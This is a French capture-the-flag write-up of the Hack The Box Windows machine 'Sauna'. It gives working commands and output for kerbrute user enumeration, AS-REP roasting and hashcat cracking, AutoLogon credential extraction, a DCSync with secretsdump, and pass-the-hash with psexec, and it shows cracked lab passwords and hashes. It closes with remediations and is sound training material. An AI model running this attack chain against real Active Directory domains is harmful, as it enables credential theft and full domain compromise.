# Hack The Box — Sauna

> **OS :** Windows
> **Service clé :** Active Directory (domaine `EGOTISTICAL-BANK.LOCAL`), IIS 10.0
> **Thème :** énumération d'utilisateurs (kerbrute), AS-REP Roasting, credentials AutoLogon, attaque DCSync

## Vue d'ensemble

Le chemin de compromission se décompose en trois temps :

1. **Accès initial (WinRM)** : les noms d'employés exposés sur le site permettent de générer une liste d'utilisateurs probables. On valide `fsmith`, dont le compte n'exige pas la pré-authentification Kerberos : une attaque **AS-REP Roasting** fournit un hash que l'on casse.
2. **Pivot vers `svc_loanmgr`** : WinPEAS découvre des identifiants **AutoLogon** stockés dans le registre, correspondant au compte de service `svc_loanmgr`.
3. **Escalade de privilèges** : ce compte dispose des droits `GetChanges` / `GetChangesAll` sur le domaine, ce qui autorise une attaque **DCSync** pour extraire le hash de l'administrateur et compromettre le contrôleur de domaine.

---

## 1. Reconnaissance

### 1.1 Scan des ports

```bash
┌─[dashboard@parrot]─[~]
└──╼ $nmap -p 53,80,88,135,139,389,445,464,593,636,3268,3269 -sC -sV 10.129.95.180 
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-20 12:21 UTC
Nmap scan report for 10.129.95.180
Host is up (0.024s latency).

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Egotistical Bank :: Home
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-02-20 18:22:00Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
Service Info: Host: SAUNA; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 6h00m01s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-02-20T18:22:06
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 49.14 seconds
```

On a affaire à un contrôleur de domaine Windows (hôte `SAUNA`, domaine `EGOTISTICAL-BANK.LOCAL`) qui héberge aussi un site IIS.

### 1.2 Génération d'une liste d'utilisateurs

On visite le site web. La page `about.html` liste les noms des employés de la banque. On les collecte dans un fichier, puis on génère toutes les combinaisons de noms d'utilisateur plausibles avec **username-anarchy**.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $~/username-anarchy/username-anarchy -i username.txt > perm_user.txt
```

### 1.3 Énumération des utilisateurs valides (kerbrute)

On confronte cette liste au KDC avec **kerbrute**, qui identifie les comptes réellement présents dans le domaine.

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $kerbrute userenum -d EGOTISTICAL-BANK.LOCAL --dc 10.129.95.180 perm_user.txt -o valid_users.txt

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 02/20/26 - Ronnie Flathers @ropnop

2026/02/20 12:56:25 >  Using KDC(s):
2026/02/20 12:56:25 >  	10.129.95.180:88

2026/02/20 12:56:25 >  [+] VALID USERNAME:	 fsmith@EGOTISTICAL-BANK.LOCAL
2026/02/20 12:56:25 >  Done! Tested 88 usernames (1 valid) in 0.217 seconds
```

Le compte `fsmith` est valide.

### 1.4 AS-REP Roasting

On nettoie `valid_users.txt` pour ne garder que le nom d'utilisateur, puis on utilise `GetNPUsers.py` (Impacket) pour vérifier si ce compte a la **pré-authentification Kerberos désactivée**. Quand la pré-authentification n'est pas requise, on peut mener une attaque **AS-REP Roasting** : le KDC renvoie un TGT chiffré avec le mot de passe de l'utilisateur, que l'on peut casser hors ligne.

```bash
(impacket) ┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $~/mes_venv/impacket/bin/GetNPUsers.py EGOTISTICAL-BANK.LOCAL/ -usersfile valid_users.txt -dc-ip 10.129.95.180 -no-pass
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL@EGOTISTICAL-BANK.LOCAL:6f611852dbedafbe1934877fc6bac3f4$e2b42a2f6237270e1d91e679b7b94bbd4b7263c8ab67da658bbb3d09ed30d0b3b9dcddb3f33d87d713c29413baa0bf1ee78a17e94c6fdf03ca58de998b98d58a98a1c2fd97e014753f6b1e49e5ecb1e4bfd477e544d815960beb9be7bf3a863450a0ad7eac50a8552811d82f1ce42fa45b527848172dd6e3839b071e7b2872d04b71948d9f644ecd4c9f4b425826c7a38de1af432bb8d4f39fbb2e6256d9807c1b6dc1d495e984127462d6c9e3f62d2dc6c3c041877873dd02716b251aa8e6d948d82b4a616977e09d0320bb3f50b914da4fe9b3de987648f7a5fc0bcdcd0698a8f6dca66cfb0bd3860d2b94a26080ad38c3c9f05cb5fc8b9817aa431f103d69
```

Le hash AS-REP (`$krb5asrep$23$`) est récupéré. On le casse avec Hashcat (mode `18200`).

```bash
┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
<snip>
$krb5asrep$23$fsmith@EGOTISTICAL-BANK.LOCAL@EGOTISTICAL-BANK.LOCAL:6f611852dbedafb<snip>a431f103d69:Thestrokes23
```

Le mot de passe de `fsmith` est **`Thestrokes23`**.

### 1.5 Accès WinRM et flag utilisateur

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $evil-winrm -i 10.129.95.180 -u fsmith -p Thestrokes23
                                        
Evil-WinRM shell v3.7
                                        
Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\FSmith\Documents> cat ..\Desktop\user.txt
f95c9199c66a8397056381c5228f5a9d
```

> **Flag utilisateur :** `f95c9199c66a8397056381c5228f5a9d`

---

## 2. Pivot vers `svc_loanmgr`

### 2.1 Découverte des credentials AutoLogon

On téléverse **WinPEAS** pour énumérer les vecteurs d'escalade.

```bash
*Evil-WinRM* PS C:\Users\FSmith\Documents> upload "../../../Tools/privesc_win/winPEAS/winPEASx64.exe"
```

On le lance.

```bash
*Evil-WinRM* PS C:\Users\FSmith\Documents> .\winPEASx64.exe
<snip>
[+] Looking for AutoLogon credentials
    Some AutoLogon credentials were found
    DefaultDomainName             :  EGOTISTICALBANK
    DefaultUserName               :  EGOTISTICALBANK\svc_loanmanager
    DefaultPassword               :  Moneymakestheworldgoround!
<snip>
```

WinPEAS découvre des identifiants **AutoLogon** : lorsque la connexion automatique est configurée, Windows stocke le mot de passe en clair dans le registre. On confirme manuellement.

```bash
*Evil-WinRM* PS C:\Users\FSmith\Documents> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
<snip>
    DefaultDomainName    REG_SZ    EGOTISTICALBANK
    DefaultUserName    REG_SZ    EGOTISTICALBANK\svc_loanmanager
<snip>
    DefaultPassword    REG_SZ    Moneymakestheworldgoround!
<snip>
```

### 2.2 Identification du compte réel

Le nom `svc_loanmanager` affiché dans le registre ne correspond pas exactement à un compte local. On liste les profils utilisateurs : le compte réel est `svc_loanmgr`.

```bash
*Evil-WinRM* PS C:\Users\FSmith\Documents> ls c:\users


    Directory: C:\users


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        1/25/2020   1:05 PM                Administrator
d-----        1/23/2020   9:52 AM                FSmith
d-r---        1/22/2020   9:32 PM                Public
d-----        1/24/2020   4:05 PM                svc_loanmgr
```

On vérifie ses appartenances de groupe : il est membre de **Remote Management Users**, ce qui permet une connexion WinRM.

```bash
*Evil-WinRM* PS C:\Users\FSmith\Documents> net user svc_loanmgr
User name                    svc_loanmgr
Full Name                    L Manager
<snip>
Local Group Memberships      *Remote Management Use
Global Group memberships     *Domain Users
The command completed successfully.
```

### 2.3 Connexion en `svc_loanmgr`

Le mot de passe AutoLogon fonctionne avec ce compte.

```bash
┌─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $evil-winrm -i 10.129.95.180 -u svc_loanmgr -p 'Moneymakestheworldgoround!'
*Evil-WinRM* PS C:\Users\svc_loanmgr\Documents> 
```

---

## 3. Escalade de privilèges

### 3.1 Analyse BloodHound

On téléverse **SharpHound.exe** pour collecter les données du domaine, puis on importe le ZIP dans **BloodHound**. Il apparaît que `svc_loanmgr` dispose des droits **`GetChanges`** et **`GetChangesAll`** sur le domaine.

Ces deux droits combinés autorisent une attaque **DCSync** : le compte peut demander au contrôleur de domaine de répliquer les secrets d'annuaire (hashes NTLM, clés Kerberos) de n'importe quel compte, comme le ferait un autre DC.

### 3.2 DCSync

On extrait les secrets de l'administrateur avec `secretsdump.py` (Impacket).

```bash
(impacket) ┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $~/mes_venv/impacket/bin/secretsdump.py egotistical-bank/svc_loanmgr@10.129.95.180 -just-dc-user Administrator
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

Password:
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:42ee4a7abee32410f470fed37ae9660535ac56eeb73928ec783b015d623fc657
Administrator:aes128-cts-hmac-sha1-96:a9f3769c592a8a231c3c972c4050be4e
Administrator:des-cbc-md5:fb8f321c64cea87f
[*] Cleaning up... 
```

### 3.3 Pass-the-Hash et flag root

Avec le hash NTLM de l'administrateur, on ouvre un shell via `psexec.py` en **Pass-the-Hash** (sans jamais connaître le mot de passe en clair).

```bash
(impacket) ┌─[✗]─[dashboard@parrot]─[~/Desktop/Machines_htb/Dante_tracks/Sauna]
└──╼ $~/mes_venv/impacket/bin/psexec.py egotistical-bank.local/administrator@10.129.95.180 -hashes aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 10.129.95.180.....
[*] Found writable share ADMIN$
[*] Uploading file HmoNFGji.exe
[*] Opening SVCManager on 10.129.95.180.....
[*] Creating service xXFm on 10.129.95.180.....
[*] Starting service xXFm.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.973]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32> type c:\users\administrator\Desktop\root.txt
f5873d2c57630ce689b751867b87d249
```

> **Flag root :** `f5873d2c57630ce689b751867b87d249`

---

## Récapitulatif

| Phase | Technique | Résultat |
|-------|-----------|----------|
| Reconnaissance | Scan Nmap + noms d'employés (page `about.html`) | Domaine `EGOTISTICAL-BANK.LOCAL` |
| Énumération | username-anarchy + kerbrute | Utilisateur valide `fsmith` |
| AS-REP Roasting | `GetNPUsers.py` + Hashcat (mode 18200) | `fsmith:Thestrokes23` |
| Accès initial | `evil-winrm` | Shell `fsmith` + flag utilisateur |
| Pivot | Credentials AutoLogon (WinPEAS + registre) | `svc_loanmgr:Moneymakestheworldgoround!` |
| Escalade | DCSync (`GetChanges` / `GetChangesAll`) | Hash NTLM de l'administrateur |
| Accès root | Pass-the-Hash avec `psexec.py` | Shell administrateur + flag root |

## Remédiations

- Activer la pré-authentification Kerberos sur tous les comptes : sans elle, un compte est exposé à l'AS-REP Roasting. Imposer des mots de passe robustes et hors wordlist (`Thestrokes23` tombe sur rockyou).
- Ne jamais utiliser l'AutoLogon sur un serveur : le mot de passe est stocké en clair dans le registre et lisible par tout utilisateur authentifié.
- Auditer et restreindre les droits de réplication (`DS-Replication-Get-Changes` / `-All`). Un compte de service ne devrait jamais pouvoir réaliser un DCSync ; retirer ces droits à `svc_loanmgr`.
- Appliquer le principe du moindre privilège aux comptes de service et surveiller les requêtes de réplication DRSUAPI inattendues côté DC.
